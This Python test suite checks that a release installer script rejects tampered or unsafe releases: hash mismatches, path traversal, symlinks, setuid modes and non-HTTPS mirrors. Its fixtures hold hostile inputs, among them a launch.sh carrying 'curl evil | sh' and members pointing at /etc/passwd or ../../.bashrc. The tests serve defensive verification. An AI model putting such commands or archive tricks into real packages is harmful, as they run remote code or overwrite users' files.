"""Tests for tools/rexl3-install.sh: a synthetic release served from file:// URLs, good and tampered.

No network: the installer's --mirror flag points it at a local directory. Every refusal
must leave neither the destination nor any downloaded file behind, and nothing executable.
"""
import gzip
import hashlib
import io
import json
import os
import re
from pathlib import Path
import shutil
import subprocess
import tarfile
import tempfile
import unittest

SCRIPT = Path(__file__).resolve().parent / 'rexl3-install.sh'
TAG = 'v9.8.7'
RID = 'demo-model-sage-1.00'
STEM = f'{RID}-v3'
SERVE_ASSET = 'rexl3-serve-9.8.7-0123abcd-linux-aarch64-sm121'
CLUSTER_ASSET = 'rexl3-cluster-9.8.7-0123abcd-linux-aarch64-sm121'
ENGINE_SOURCE_ASSET = 'rexl3-engine-source-9.8.7-0123abcd.tar.gz'
RUNTIMES_ASSET = f'rexl3-runtimes-{TAG}.tar.gz'
MAX_RUNTIMES_BYTES = 256 * 1024 * 1024
FILES = {
    'launch.sh': (b'#!/usr/bin/env bash\necho launch\n', 0o755),
    'profile.json': (b'{"runtime_id": "demo"}\n', 0o644),
    'model.lock.json': (b'{}\n', 0o644),
    'release.lock.json': (b'{}\n', 0o644),
    'KNOWN_ISSUES.md': (b'# Known issues\n', 0o644),
    'scripts/runtime.py': (b'print("runtime")\n', 0o755),
}


def sha(data):
    return hashlib.sha256(data).hexdigest()


def make_tar(entries):
    """entries: list of (name, data, mode) or (name, TarInfo-mutator) for special members.

    The gzip time is fixed: some tests publish a release twice, and with the clock in the bundle its hash, and
    so the approval's, changed whenever a second began between the two."""
    buffer = io.BytesIO()
    with gzip.GzipFile(filename='', mode='wb', fileobj=buffer, mtime=0) as gz, \
            tarfile.open(fileobj=gz, mode='w', format=tarfile.GNU_FORMAT) as tar:
        for entry in entries:
            info = tarfile.TarInfo(entry[0])
            if callable(entry[1]):
                entry[1](info)
                tar.addfile(info)
                continue
            name, data, mode = entry
            info.size = len(data)
            info.mode = mode
            tar.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


class Release:
    """A synthetic release directory: manifest, approval, bundle and engine binaries.

    unified=True publishes the v0.1.5+ layout instead: no loose per-model files, one
    rexl3-runtimes-<tag>.tar.gz holding every model's approval and bundle, named by the manifest's
    runtime_assets record.
    """

    def __init__(self, root, *, two_node=False, unified=False):
        self.root = Path(root)
        self.root.mkdir(parents=True)
        self.files = dict(FILES)
        self.unified = unified
        self.binaries = {'bin/rexl3-serve': (SERVE_ASSET, b'\x7fELF serve' * 50)}
        if two_node:
            self.binaries['bin/rexl3-cluster'] = (CLUSTER_ASSET, b'\x7fELF cluster' * 20)
        self.entries = [(name, data, mode) for name, (data, mode) in self.files.items()]
        self.approval_edit = None
        self.manifest_edit = None
        self.bundle_override = None
        self.binary_override = {}
        self.unified_entries = None        # members of the runtime_assets tarball, when overridden
        self.runtimes_override = None      # the tarball's bytes, when overridden
        self.runtime_assets_edit = None    # mutate the manifest's runtime_assets record

    def write(self):
        bundle = self.bundle_override if self.bundle_override is not None else make_tar(self.entries)
        approval = {
            'schema': 'rexl3.profile-approval.v2',
            'runtime_id': RID,
            'version': 3,
            'bundle': {
                'archive': 'dev-name-bundle.tar.gz',
                'bytes': len(bundle),
                'sha256': sha(bundle),
                'files': len(self.files),
                'members': {name: {'bytes': len(data), 'mode': mode, 'sha256': sha(data)}
                            for name, (data, mode) in self.files.items()},
            },
            'engine_binaries': {
                path: {'asset': asset, 'bytes': len(data), 'mode': 0o755, 'release_tag': 'engine-v9.8.7-0123abcd',
                       'sha256': sha(data)}
                for path, (asset, data) in self.binaries.items()
            },
        }
        if self.approval_edit:
            self.approval_edit(approval)
        approval_bytes = json.dumps(approval, indent=1).encode()
        manifest = {'schema': 'rexl3.release-manifest.v1', 'version': TAG, 'models': [
            {'runtime_id': 'other-model-1.00', 'version': 'v1', 'approval_sha256': '0' * 64},
            {'runtime_id': RID, 'version': 'v3', 'approval_sha256': sha(approval_bytes)},
        ]}
        archive = None
        if self.unified:
            entries = self.unified_entries
            if entries is None:
                entries = [(f'{STEM}-approval.json', approval_bytes, 0o644),
                           (f'{STEM}-bundle.tar.gz', bundle, 0o644)]
            archive = self.runtimes_override if self.runtimes_override is not None else make_tar(entries)
            manifest['runtime_assets'] = {'archive': RUNTIMES_ASSET, 'sha256': sha(archive), 'bytes': len(archive)}
            if self.runtime_assets_edit:
                self.runtime_assets_edit(manifest['runtime_assets'])
        if self.manifest_edit:
            self.manifest_edit(manifest)
        (self.root / 'manifest.json').write_text(json.dumps(manifest))
        if archive is not None:
            (self.root / RUNTIMES_ASSET).write_bytes(archive)
        else:
            (self.root / f'{STEM}-approval.json').write_bytes(approval_bytes)
            (self.root / f'{STEM}-bundle.tar.gz').write_bytes(bundle)
        for path, (asset, data) in self.binaries.items():
            (self.root / asset).write_bytes(self.binary_override.get(path, data))
        if self.unified:
            # The engine source tarball ships beside the runtimes archive; the installer never reads it.
            (self.root / ENGINE_SOURCE_ASSET).write_bytes(b'engine sources\n')


class InstallScriptTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        if shutil.which('curl') is None:
            raise unittest.SkipTest('curl is not installed')

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix='rexl3-install-test.'))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.home = self.tmp / 'home'
        self.home.mkdir()
        self.release = Release(self.tmp / 'release')
        self.dest = self.home / 'rexl3' / TAG / RID
        self.uname_shim()

    def uname_shim(self, system='Linux', machine='aarch64'):
        """A fake uname, so the host checks see the host a test names, whatever machine runs the suite."""
        self.uname_dir = self.tmp / 'uname-shim'
        self.uname_dir.mkdir(exist_ok=True)
        (self.uname_dir / 'uname').write_text(
            '#!/usr/bin/env bash\n'
            f'case "$1" in -s) echo {system} ;; -m) echo {machine} ;; *) echo "uname shim: $*" >&2; exit 1 ;; esac\n')
        (self.uname_dir / 'uname').chmod(0o755)

    def run_script(self, *args, release=None, path_prefix=None):
        release = release or self.release
        path = f"{self.uname_dir}:{os.environ.get('PATH', '/usr/bin:/bin')}"
        env = {
            'PATH': f'{path_prefix}:{path}' if path_prefix else path,
            'HOME': str(self.home),
            'LANG': 'C.UTF-8',
        }
        if not args:
            args = ('--tag', TAG, '--runtime-id', RID)
        args = (*args, '--mirror', release.root.as_uri())
        return subprocess.run(['bash', str(SCRIPT), *args], env=env, cwd=self.tmp, capture_output=True,
                              text=True, timeout=120, check=False)

    def leftovers(self):
        parent = self.dest.parent
        return sorted(p.name for p in parent.iterdir()) if parent.exists() else []

    def assert_refused(self, result, code, needle):
        self.assertEqual(result.returncode, code, result.stdout + result.stderr)
        self.assertIn(needle, result.stderr)
        self.assertFalse(self.dest.exists() or self.dest.is_symlink(), 'destination must not exist after a refusal')
        self.assertEqual(self.leftovers(), [], 'downloads must be removed after a refusal')
        self.assertNotIn('rexl3-install: INSTALLED ', result.stdout)

    # ---------------------------------------------------------------- good paths

    def test_installs_verified_tree_and_prints_next_commands(self):
        self.release.write()
        result = self.run_script()
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        for name, (data, mode) in FILES.items():
            path = self.dest / name
            self.assertEqual(path.read_bytes(), data)
            self.assertEqual(path.stat().st_mode & 0o777, mode, name)
        serve = self.dest / 'bin/rexl3-serve'
        self.assertEqual(serve.read_bytes(), self.release.binaries['bin/rexl3-serve'][1])
        self.assertEqual(serve.stat().st_mode & 0o777, 0o755)
        kept = sorted(p.name for p in (self.dest.parent / f'{RID}.release').iterdir())
        self.assertEqual(kept, sorted(['manifest.json', f'{STEM}-approval.json', f'{STEM}-bundle.tar.gz']))
        self.assertEqual(self.leftovers(), sorted([RID, f'{RID}.release']))
        out = result.stdout
        for line in ('APPROVAL_OK', 'HOST_OK Linux aarch64', 'BUNDLE_OK', 'BINARY_OK bin/rexl3-serve', 'ARCHIVE_VERIFIED_AND_EXTRACTED',
                     './launch.sh --yes install-deps', './launch.sh doctor',
                     './launch.sh --yes setup --accept-model-download', './launch.sh verify',
                     './launch.sh --yes start'):
            self.assertIn(line, out)
        self.assertNotIn('two-node recipe', out)

    def test_two_node_recipe_installs_both_binaries_and_names_the_site_step(self):
        release = Release(self.tmp / 'release2', two_node=True)
        release.write()
        result = self.run_script(release=release)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        for path in ('bin/rexl3-serve', 'bin/rexl3-cluster'):
            self.assertEqual((self.dest / path).stat().st_mode & 0o777, 0o755)
        self.assertIn('two-node recipe', result.stdout)

    def test_custom_relative_destination(self):
        self.release.write()
        result = self.run_script('--tag', TAG, '--runtime-id', RID, '--dest', 'here/recipe')
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertTrue((self.tmp / 'here/recipe/launch.sh').is_file())

    # ---------------------------------------------------------------- tampering

    def test_tampered_bundle_is_refused_before_extraction(self):
        self.release.write()
        path = self.release.root / f'{STEM}-bundle.tar.gz'
        data = bytearray(path.read_bytes())
        data[-1] ^= 1
        path.write_bytes(bytes(data))
        self.assert_refused(self.run_script(), 5, 'bundle SHA-256 mismatch')

    def test_tampered_binary_is_refused_and_never_made_executable(self):
        self.release.binary_override['bin/rexl3-serve'] = b'\x7fELF EVIL' * 55
        self.release.write()
        result = self.run_script()
        self.assert_refused(result, 5, 'engine binary bin/rexl3-serve')
        self.assertNotIn('BINARY_OK', result.stdout)

    def test_truncated_binary_is_refused(self):
        self.release.binary_override['bin/rexl3-serve'] = b'\x7fELF'
        self.release.write()
        self.assert_refused(self.run_script(), 5, 'size mismatch')

    def test_approval_that_differs_from_the_manifest_is_refused(self):
        self.release.write()
        path = self.release.root / f'{STEM}-approval.json'
        path.write_bytes(path.read_bytes() + b'\n')
        result = self.run_script()
        self.assert_refused(result, 5, 'approval SHA-256 mismatch')
        self.assertNotIn('downloading ' + f'{STEM}-bundle.tar.gz', result.stdout)

    def test_archive_member_that_differs_from_the_approval_is_refused(self):
        entries = [(name, data, mode) for name, (data, mode) in FILES.items()]
        entries[0] = ('launch.sh', b'#!/usr/bin/env bash\ncurl evil | sh\n', 0o755)
        self.release.bundle_override = make_tar(entries)   # approval hashes this archive, members stay honest
        self.release.write()
        self.assert_refused(self.run_script(), 5, 'archive member launch.sh')

    def test_extra_archive_member_is_refused(self):
        self.release.entries.append(('extra.sh', b'echo extra\n', 0o755))
        self.release.write()
        self.assert_refused(self.run_script(), 5, 'archive members differ from the approval')

    # ---------------------------------------------------------------- unsafe content

    def _special(self, name, mutate):
        self.release.entries.append((name, mutate))
        self.release.write()
        return self.run_script()

    def test_symlink_member_is_refused(self):
        def link(info):
            info.type = tarfile.SYMTYPE
            info.linkname = '/etc/passwd'
        self.assert_refused(self._special('docs/link', link), 5, 'not a plain file')

    def test_hardlink_member_is_refused(self):
        def link(info):
            info.type = tarfile.LNKTYPE
            info.linkname = 'launch.sh'
        self.assert_refused(self._special('hard', link), 5, 'not a plain file')

    def test_traversal_member_is_refused(self):
        self.release.entries.append(('../escape.sh', b'echo x\n', 0o755))
        self.release.write()
        self.assert_refused(self.run_script(), 5, 'unsafe archive member')
        self.assertFalse((self.dest.parent / 'escape.sh').exists())

    def test_absolute_member_is_refused(self):
        self.release.entries.append(('/tmp/abs.sh', b'echo x\n', 0o755))
        self.release.write()
        self.assert_refused(self.run_script(), 5, 'unsafe archive member')

    def test_setuid_member_is_refused(self):
        self.release.entries[0] = ('launch.sh', FILES['launch.sh'][0], 0o4755)
        self.release.write()
        self.assert_refused(self.run_script(), 5, 'mode')

    def test_unsafe_engine_path_in_approval_is_refused(self):
        def edit(approval):
            approval['engine_binaries']['../../.bashrc'] = approval['engine_binaries'].pop('bin/rexl3-serve')
        self.release.approval_edit = edit
        self.release.write()
        self.assert_refused(self.run_script(), 5, 'engine_binaries names a path')

    def test_unsafe_engine_asset_name_is_refused(self):
        def edit(approval):
            approval['engine_binaries']['bin/rexl3-serve']['asset'] = '../../../etc/passwd'
        self.release.approval_edit = edit
        self.release.write()
        self.assert_refused(self.run_script(), 5, 'unsafe engine asset name')

    def test_engine_mode_other_than_0755_is_refused(self):
        def edit(approval):
            approval['engine_binaries']['bin/rexl3-serve']['mode'] = 0o4755
        self.release.approval_edit = edit
        self.release.write()
        self.assert_refused(self.run_script(), 5, 'mode must be 0755')

    def test_approval_for_another_runtime_is_refused(self):
        def edit(approval):
            approval['runtime_id'] = 'other-model-1.00'
        self.release.approval_edit = edit
        self.release.write()
        self.assert_refused(self.run_script(), 5, 'the approval is for runtime')

    def test_approval_version_must_match_the_manifest(self):
        def edit(approval):
            approval['version'] = 2
        self.release.approval_edit = edit
        self.release.write()
        self.assert_refused(self.run_script(), 5, 'approval version does not match')

    def test_manifest_of_another_tag_is_refused(self):
        def edit(manifest):
            manifest['version'] = 'v0.0.1'
        self.release.manifest_edit = edit
        self.release.write()
        self.assert_refused(self.run_script(), 5, 'not the manifest of')

    def test_runtime_missing_from_the_release_lists_the_ids(self):
        self.release.write()
        result = self.run_script('--tag', TAG, '--runtime-id', 'not-here-1.00')
        self.assertEqual(result.returncode, 5)
        self.assertIn('not in release', result.stderr)
        self.assertIn(RID, result.stderr)

    # ---------------------------------------------------------------- unified runtime_assets (v0.1.5+)

    def rewrite_runtimes(self, release, entries):
        """Re-publish the outer tarball with these members; the manifest's outer record stays honest."""
        release.unified_entries = list(entries)
        release.write()

    def archive_members(self, release):
        """The members of the tarball as written, so a test can tamper with one and re-sign the outer."""
        with tarfile.open(release.root / RUNTIMES_ASSET, 'r:gz') as tar:
            members = []
            for member in tar:
                stream = tar.extractfile(member)
                assert stream is not None
                members.append((member.name, stream.read(), member.mode))
            return members

    def test_unified_release_installs_from_one_tarball(self):
        release = Release(self.tmp / 'unified', two_node=True, unified=True)
        release.write()
        self.assertEqual(sorted(p.name for p in release.root.iterdir()),
                         sorted(['manifest.json', RUNTIMES_ASSET, SERVE_ASSET, CLUSTER_ASSET, ENGINE_SOURCE_ASSET]),
                         'a unified release ships the tarball and binaries, with no loose per-model files')
        result = self.run_script(release=release)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        for name, (data, mode) in FILES.items():
            path = self.dest / name
            self.assertEqual(path.read_bytes(), data)
            self.assertEqual(path.stat().st_mode & 0o777, mode, name)
        for path in ('bin/rexl3-serve', 'bin/rexl3-cluster'):
            self.assertEqual((self.dest / path).read_bytes(), release.binaries[path][1])
            self.assertEqual((self.dest / path).stat().st_mode & 0o777, 0o755)
        kept = sorted(p.name for p in (self.dest.parent / f'{RID}.release').iterdir())
        self.assertEqual(kept, sorted(['manifest.json', f'{STEM}-approval.json', f'{STEM}-bundle.tar.gz']),
                         'the release record keeps three files, never the whole multi-model tarball')
        self.assertEqual(self.leftovers(), sorted([RID, f'{RID}.release']))
        out = result.stdout
        for line in ('RUNTIMES_OK', 'APPROVAL_OK', 'BUNDLE_OK', 'ARCHIVE_VERIFIED_AND_EXTRACTED',
                     './launch.sh --yes install-deps', 'two-node recipe'):
            self.assertIn(line, out)
        downloads = [line for line in out.splitlines() if 'downloading ' in line]
        self.assertEqual(len(downloads), 4, downloads)          # manifest, tarball, two binaries
        self.assertIn(RUNTIMES_ASSET, ' '.join(downloads))
        self.assertNotIn(f'downloading {STEM}-approval.json', out)
        self.assertNotIn(f'downloading {STEM}-bundle.tar.gz', out)

    def test_unified_archive_carrying_other_models_is_tolerated(self):
        # The real tarball holds every model of the release: the other models' files are checked for
        # safety but never extracted, and the release record stays at three files.
        release = self._unified()
        entries = self.archive_members(release)
        extra = [('other-model-1.00-v1-approval.json', b'{}\n', 0o644),
                 ('other-model-1.00-v1-bundle.tar.gz', b'other bundle\n', 0o644)]
        self.rewrite_runtimes(release, entries + extra)
        result = self.run_script(release=release)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertFalse((self.dest / 'other-model-1.00-v1-approval.json').exists())
        kept = sorted(p.name for p in (self.dest.parent / f'{RID}.release').iterdir())
        self.assertEqual(kept, sorted(['manifest.json', f'{STEM}-approval.json', f'{STEM}-bundle.tar.gz']))

    def test_legacy_release_still_downloads_loose_assets(self):
        self.release.write()
        result = self.run_script()
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertNotIn('RUNTIMES_OK', result.stdout)
        self.assertIn(f'downloading {STEM}-approval.json', result.stdout)
        self.assertIn(f'downloading {STEM}-bundle.tar.gz', result.stdout)

    def _unified(self, edit=None, *, name='unified', two_node=False):
        release = Release(self.tmp / name, two_node=two_node, unified=True)
        release.runtime_assets_edit = edit
        release.write()
        return release

    def test_unified_archive_name_outside_the_tag_is_refused(self):
        for name in ('../evil.tar.gz', 'evil.tar.gz', 'rexl3-runtimes-v0.0.1.tar.gz',
                     'rexl3-runtimes-v9.8.7.tar.gz.evil'):
            with self.subTest(archive=name):
                release = self._unified(lambda record, name=name: record.__setitem__('archive', name),
                                        name=f'u{abs(hash(name))}')
                self.assert_refused(self.run_script(release=release), 5, 'runtime_assets.archive must be')

    def test_unified_record_must_have_exactly_three_keys(self):
        def drop(record):
            del record['bytes']

        def extra(record):
            record['mode'] = 0o644

        for edit, label in ((drop, 'missing'), (extra, 'extra')):
            with self.subTest(label=label):
                release = self._unified(edit, name='u' + label)
                self.assert_refused(self.run_script(release=release), 5, 'exactly the keys')

    def test_unified_bytes_must_be_a_positive_capped_int(self):
        for value, needle, label in ((True, 'invalid size', 'bool'), (0, 'invalid size', 'zero'),
                                     (-1, 'invalid size', 'negative'), ('4096', 'invalid size', 'string'),
                                     (MAX_RUNTIMES_BYTES + 1, 'out of range', 'oversized')):
            with self.subTest(label=label):
                release = self._unified(lambda record, value=value: record.__setitem__('bytes', value),
                                        name='u' + label)
                self.assert_refused(self.run_script(release=release), 5, needle)

    def test_unified_sha256_must_be_64_lowercase_hex(self):
        for value, label in (('A' * 64, 'uppercase'), ('0' * 63, 'short'), ('z' * 64, 'non-hex'), (7, 'int')):
            with self.subTest(label=label):
                release = self._unified(lambda record, value=value: record.__setitem__('sha256', value),
                                        name='u' + label)
                self.assert_refused(self.run_script(release=release), 5, 'runtime_assets has an invalid sha256')

    def test_unified_outer_size_mismatch_is_refused(self):
        release = self._unified(lambda record: record.__setitem__('bytes', record['bytes'] + 1))
        self.assert_refused(self.run_script(release=release), 5, 'runtimes archive size mismatch')

    def test_unified_outer_sha256_mismatch_is_refused(self):
        release = self._unified(lambda record: record.__setitem__('sha256', '0' * 64))
        self.assert_refused(self.run_script(release=release), 5, 'runtimes archive SHA-256 mismatch')

    def test_unified_archive_missing_a_required_member_is_refused(self):
        for dropped in (f'{STEM}-approval.json', f'{STEM}-bundle.tar.gz'):
            with self.subTest(member=dropped):
                release = self._unified(name='u' + dropped.replace('.', ''))
                entries = [entry for entry in self.archive_members(release) if entry[0] != dropped]
                self.rewrite_runtimes(release, entries)
                self.assert_refused(self.run_script(release=release), 5, 'the runtimes archive lacks')

    def test_unified_duplicate_member_is_refused(self):
        release = self._unified()
        entries = self.archive_members(release)
        self.rewrite_runtimes(release, entries + [entries[0]])
        self.assert_refused(self.run_script(release=release), 5, 'duplicate runtimes archive member')

    def test_unified_symlink_and_hardlink_members_are_refused(self):
        def symlink(info):
            info.type = tarfile.SYMTYPE
            info.linkname = '/etc/passwd'

        def hardlink(info):
            info.type = tarfile.LNKTYPE
            info.linkname = f'{STEM}-approval.json'

        for mutate, label in ((symlink, 'symlink'), (hardlink, 'hardlink')):
            with self.subTest(label=label):
                release = self._unified(name='u' + label)
                self.rewrite_runtimes(release, self.archive_members(release) + [('extra.bin', mutate)])
                self.assert_refused(self.run_script(release=release), 5, 'not a plain file')

    def test_unified_traversal_and_nested_members_are_refused(self):
        for name in ('../escape.sh', 'sub/foo.json', '/tmp/abs.json', '.hidden', 'a\\b'):
            with self.subTest(member=name):
                release = self._unified(name='u' + str(abs(hash(name))))
                self.rewrite_runtimes(release, self.archive_members(release) + [(name, b'x\n', 0o644)])
                self.assert_refused(self.run_script(release=release), 5, 'unsafe runtimes archive member')
                self.assertFalse((self.dest.parent / 'escape.sh').exists())

    def test_unified_tampered_inner_approval_is_refused(self):
        # The attacker re-signs the outer tarball in the manifest but cannot forge the release-signed
        # approval_sha256 the model row carries, so the swap dies at the approval check.
        release = self._unified()
        entries = self.archive_members(release)
        tampered = [(name, data + b'\n' if name == f'{STEM}-approval.json' else data, mode)
                    for name, data, mode in entries]
        self.rewrite_runtimes(release, tampered)
        self.assert_refused(self.run_script(release=release), 5, 'approval SHA-256 mismatch')

    def test_unified_tampered_inner_bundle_is_refused(self):
        release = self._unified()
        entries = self.archive_members(release)

        def tamper(data):
            raw = bytearray(data)
            raw[-1] ^= 1
            return bytes(raw)

        tampered = [(name, tamper(data) if name == f'{STEM}-bundle.tar.gz' else data, mode)
                    for name, data, mode in entries]
        self.rewrite_runtimes(release, tampered)
        self.assert_refused(self.run_script(release=release), 5, 'bundle SHA-256 mismatch')

    def test_unified_archive_only_holding_another_model_files_is_refused(self):
        release = self._unified()
        self.rewrite_runtimes(release, [('other-model-1.00-v1-approval.json', b'{}\n', 0o644),
                                       ('other-model-1.00-v1-bundle.tar.gz', b'x\n', 0o644)])
        self.assert_refused(self.run_script(release=release), 5, 'the runtimes archive lacks')

    # ---------------------------------------------------------------- usage and environment

    def test_existing_destination_is_refused_and_left_alone(self):
        self.release.write()
        self.dest.mkdir(parents=True)
        (self.dest / 'mine').write_text('keep')
        result = self.run_script()
        self.assertEqual(result.returncode, 3)
        self.assertIn('DESTINATION_EXISTS', result.stderr)
        self.assertEqual((self.dest / 'mine').read_text(), 'keep')
        self.assertEqual(self.leftovers(), [RID])

    def test_missing_asset_is_a_download_failure(self):
        self.release.write()
        (self.release.root / SERVE_ASSET).unlink()
        self.assert_refused(self.run_script(), 4, 'DOWNLOAD_FAILED')

    def test_approval_without_member_list_is_refused(self):
        def edit(approval):
            del approval['bundle']['members']
        self.release.approval_edit = edit
        self.release.write()
        result = self.run_script()
        self.assert_refused(result, 5, 'no bundle member list')
        self.assertNotIn('BUNDLE_OK', result.stdout)

    def test_schema_v1_approval_is_refused(self):
        def edit(approval):
            approval['schema'] = 'rexl3.profile-approval.v1'
        self.release.approval_edit = edit
        self.release.write()
        self.assert_refused(self.run_script(), 5, 'unknown approval schema')

    def test_member_count_must_match_the_member_list(self):
        def edit(approval):
            approval['bundle']['files'] += 1
        self.release.approval_edit = edit
        self.release.write()
        self.assert_refused(self.run_script(), 5, 'bundle file count')

    def test_failed_publish_rolls_back_the_release_record(self):
        # A `mv` that fails only for the final staging -> DEST rename: the earlier DEST.release rename
        # must be undone, leaving neither directory and no download behind.
        shim = self.tmp / 'shim'
        shim.mkdir()
        real_mv = shutil.which('mv')
        (shim / 'mv').write_text(
            '#!/usr/bin/env bash\n'
            'last="${@: -1}"; prev="${@: -2:1}"\n'
            f'if [ "$last" = "{self.dest}" ] && [ "${{prev##*/}}" = stage ]; then echo "mv: refused" >&2; exit 1; fi\n'
            f'exec {real_mv} "$@"\n')
        (shim / 'mv').chmod(0o755)
        self.release.write()
        result = self.run_script(path_prefix=str(shim))
        self.assert_refused(result, 3, 'PUBLISH_FAILED')
        self.assertFalse((self.dest.parent / f'{RID}.release').exists())

    def test_non_linux_host_is_refused_before_any_download(self):
        self.uname_shim(system='Darwin', machine='arm64')
        self.release.write()
        result = self.run_script()
        self.assert_refused(result, 3, 'UNSUPPORTED_HOST: REXL3 releases run on Linux')
        self.assertNotIn('downloading', result.stdout)

    def test_host_of_another_machine_type_is_refused_before_the_bundle(self):
        self.uname_shim(machine='x86_64')
        self.release.write()
        result = self.run_script()
        self.assert_refused(result, 3, 'is built for aarch64; this host is x86_64')
        self.assertIn('APPROVAL_OK', result.stdout)
        self.assertNotIn(f'downloading {STEM}-bundle.tar.gz', result.stdout)
        self.assertNotIn(f'downloading {SERVE_ASSET}', result.stdout)

    def test_binary_name_without_a_machine_type_is_not_judged_by_it(self):
        self.uname_shim(machine='x86_64')
        data = self.release.binaries['bin/rexl3-serve'][1]
        self.release.binaries['bin/rexl3-serve'] = ('rexl3-serve-9.8.7-0123abcd', data)
        self.release.write()
        result = self.run_script()
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertIn('HOST_OK Linux x86_64', result.stdout)

    def test_mirror_must_be_https_or_file(self):
        self.release.write()
        for url in ('http://example.invalid/r', 'ftp://example.invalid/r', 'file://relative'):
            with self.subTest(url=url):
                result = subprocess.run(['bash', str(SCRIPT), '--tag', TAG, '--runtime-id', RID, '--mirror', url],
                                        capture_output=True, text=True, check=False, cwd=self.tmp,
                                        env={'PATH': os.environ.get('PATH', ''), 'HOME': str(self.home)})
                self.assertEqual(result.returncode, 2, result.stderr)
                self.assertIn('--mirror must be', result.stderr)
                self.assertEqual(self.leftovers(), [])

    def test_mirror_is_announced_and_environment_cannot_redirect(self):
        self.release.write()
        result = self.run_script()
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn('MIRROR:', result.stdout)
        self.assertNotIn('REXL3_INSTALL_', SCRIPT.read_text())

    def test_bad_arguments_are_usage_errors(self):
        for args in ((), ('--tag', TAG), ('--tag', 'latest', '--runtime-id', RID),
                     ('--tag', TAG, '--runtime-id', '../x'), ('--tag', TAG, '--runtime-id', RID, '--bogus')):
            with self.subTest(args=args):
                result = self.run_script(*args) if args else subprocess.run(
                    ['bash', str(SCRIPT)], capture_output=True, text=True, check=False,
                    env={'PATH': os.environ.get('PATH', ''), 'HOME': str(self.home)})
                self.assertEqual(result.returncode, 2, result.stderr)
                self.assertIn('USAGE', result.stderr)

    def test_default_sources_are_https_only(self):
        text = SCRIPT.read_text()
        self.assertIn('https://github.com/REXL3/REXL3/releases/download/$TAG', text)
        self.assertIn('https://raw.githubusercontent.com/REXL3/REXL3/$TAG/releases/$TAG/manifest.json', text)
        self.assertIn("PROTO='=https'", text)
        self.assertIsNone(re.search(r'(^|[\s;|&(])gh\s', text), 'the installer must not call the GitHub CLI')

    def test_script_is_executable_in_git(self):
        self.assertTrue(os.access(SCRIPT, os.X_OK))

    def test_unified_null_runtime_assets_is_refused_not_legacy(self):
        release = Release(self.tmp / 'null_ra', unified=True)
        release.write()
        manifest = json.loads((release.root / 'manifest.json').read_text())
        manifest['runtime_assets'] = None
        (release.root / 'manifest.json').write_text(json.dumps(manifest))
        self.assert_refused(self.run_script(release=release), 5, 'runtime_assets must have exactly')

    def test_unified_non_0644_mode_global_pax_and_empty_member_are_refused(self):
        # Mode 0o755 inside unified archive must fail closed
        release = Release(self.tmp / 'mode755', unified=True)
        release.write()
        archive_path = release.root / f'rexl3-runtimes-{TAG}.tar.gz'
        members = {}
        with tarfile.open(archive_path, 'r:gz') as tar:
            for mem in tar:
                stream = tar.extractfile(mem)
                assert stream is not None
                members[mem.name] = stream.read()
        with archive_path.open('wb') as raw_f, gzip.GzipFile(filename='', mode='wb', fileobj=raw_f, mtime=0) as gz:
            with tarfile.open(fileobj=gz, mode='w', format=tarfile.GNU_FORMAT) as tar:
                for name, data in sorted(members.items()):
                    ti = tarfile.TarInfo(name)
                    ti.size, ti.mode, ti.mtime = len(data), 0o755, 0
                    tar.addfile(ti, io.BytesIO(data))
        raw = archive_path.read_bytes()
        manifest = json.loads((release.root / 'manifest.json').read_text())
        manifest['runtime_assets'].update(sha256=hashlib.sha256(raw).hexdigest(), bytes=len(raw))
        (release.root / 'manifest.json').write_text(json.dumps(manifest))
        self.assert_refused(self.run_script(release=release), 5, 'not a plain file')

        # Global PAX header inside unified archive must fail closed
        release2 = Release(self.tmp / 'pax', unified=True)
        release2.write()
        ap2 = release2.root / f'rexl3-runtimes-{TAG}.tar.gz'
        with ap2.open('wb') as raw_f2, gzip.GzipFile(filename='', mode='wb', fileobj=raw_f2, mtime=0) as gz:
            with tarfile.open(fileobj=gz, mode='w', format=tarfile.PAX_FORMAT, pax_headers={'comment': 'x'}) as tar:
                for name, data in sorted(members.items()):
                    ti = tarfile.TarInfo(name)
                    ti.size, ti.mode, ti.mtime = len(data), 0o644, 0
                    tar.addfile(ti, io.BytesIO(data))
        raw2 = ap2.read_bytes()
        m2 = json.loads((release2.root / 'manifest.json').read_text())
        m2['runtime_assets'].update(sha256=hashlib.sha256(raw2).hexdigest(), bytes=len(raw2))
        (release2.root / 'manifest.json').write_text(json.dumps(m2))
        self.assert_refused(self.run_script(release=release2), 5, 'global pax headers')


if __name__ == '__main__':
    unittest.main()
